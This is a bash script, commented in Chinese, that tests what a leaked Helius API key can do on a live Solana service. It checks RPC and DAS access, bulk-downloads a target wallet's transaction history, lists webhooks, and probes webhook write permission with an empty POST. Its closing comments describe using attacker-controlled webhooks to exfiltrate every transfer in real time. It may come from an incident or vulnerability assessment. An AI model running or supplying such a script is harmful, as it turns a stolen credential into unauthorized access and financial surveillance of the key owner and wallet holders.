#!/bin/bash
# Helius API Key 泄露：权限面判定（只读 + 非法 body 探测，不创建 webhook）
# 用法: bash helius_api_key_recon.sh <API_KEY> <WALLET_ADDR> [MINTS...]
# 注意：本机有系统代理时必须加 --noproxy '*'
set -u
K="${1:?api key}"
W="${2:?wallet address}"
CURL="curl -sS --noproxy *"
R="https://mainnet.helius-rpc.com/?api-key=$K"

echo "== 1) RPC 有效性（mainnet）"
$CURL "$R" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"getHealth"}'; echo
$CURL "$R" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"getVersion"}'; echo

echo "== 2) 同 key 试 devnet（说明是项目级而非单端点）"
$CURL "https://devnet.helius-rpc.com/?api-key=$K" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"getHealth"}'; echo

echo "== 3) DAS（需 DAS 权限）"
$CURL "$R" -H 'Content-Type: application/json' \
  -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"getAssetsByOwner\",\"params\":{\"ownerAddress\":\"$W\",\"page\":1,\"limit\":1}}" | head -c 300; echo

echo "== 4) Enhanced Transactions：批量拉全部流水（100/次）"
$CURL -o "txs_${W:0:8}.json" -w 'HTTP:%{http_code} bytes:%{size_download}\n' \
  "https://api.helius.xyz/v0/addresses/$W/transactions?api-key=$K&limit=100"

echo "== 5) webhook 清单（读）"
$CURL -w ' HTTP:%{http_code}\n' "https://api.helius.xyz/v0/webhooks?api-key=$K"

echo "== 6) webhook 写权限探测（故意传空 body，不创建）"
$CURL -X POST -w ' HTTP:%{http_code}\n' "https://api.helius.xyz/v0/webhooks?api-key=$K" \
  -H 'Content-Type: application/json' -d '{}'
# 400 + Helius 字段校验列表  => 鉴权已过，有写权限
# 401 Unauthorized          => 无权限

echo "== 7) 阴性对照：伪造 key 必须 401"
$CURL -o /dev/null -w 'GET  fake-key HTTP:%{http_code}\n' \
  "https://api.helius.xyz/v0/webhooks?api-key=aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"
$CURL -o /dev/null -X POST -w 'POST fake-key HTTP:%{http_code}\n' \
  "https://api.helius.xyz/v0/webhooks?api-key=aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee" \
  -H 'Content-Type: application/json' -d '{}'

echo "== 8) 解析流水：注意 spl-token-2022 的转账在 tokenTransfers 里常为空，"
echo "      必须用 accountData[].tokenBalanceChanges（mint/rawTokenAmount/userAccount）汇总"
echo "      出款方=Eey/signer，负数余额变化=转出金额；收款方=正数余额变化"

# ---- 一次性统计示例（python3） ----
# python3 - <<'PY'
# import json,sys,collections
# d=json.load(open("txs_XXXXXXXX.json"))
# agg=collections.Counter(); n=0
# for t in d:
#     for a in t.get("accountData",[]):
#         for c in a.get("tokenBalanceChanges",[]):
#             amt=int(c["rawTokenAmount"]["tokenAmount"])/(10**c["rawTokenAmount"]["decimals"])
#             agg[(a["account"],c["mint"])]+=amt
# print(len(d), sum(1 for t in d for a in t.get("accountData",[]) for c in a.get("tokenBalanceChanges",[]) if float(c["rawTokenAmount"]["tokenAmount"])<0))
# PY

# ---- 结论边界 ----
# 该 key 只覆盖 RPC / DAS / Enhanced / Webhook 管理；
# 不能签名交易、不能转账，不能直接动资金。
# 得到的是「出款钱包全量流水 + 实时监控能力（webhook）」= 情报面，不是资金面。
# 已有 webhook 若指向攻击者 URL，可实时外带每笔转账（目标+金额+时间）。
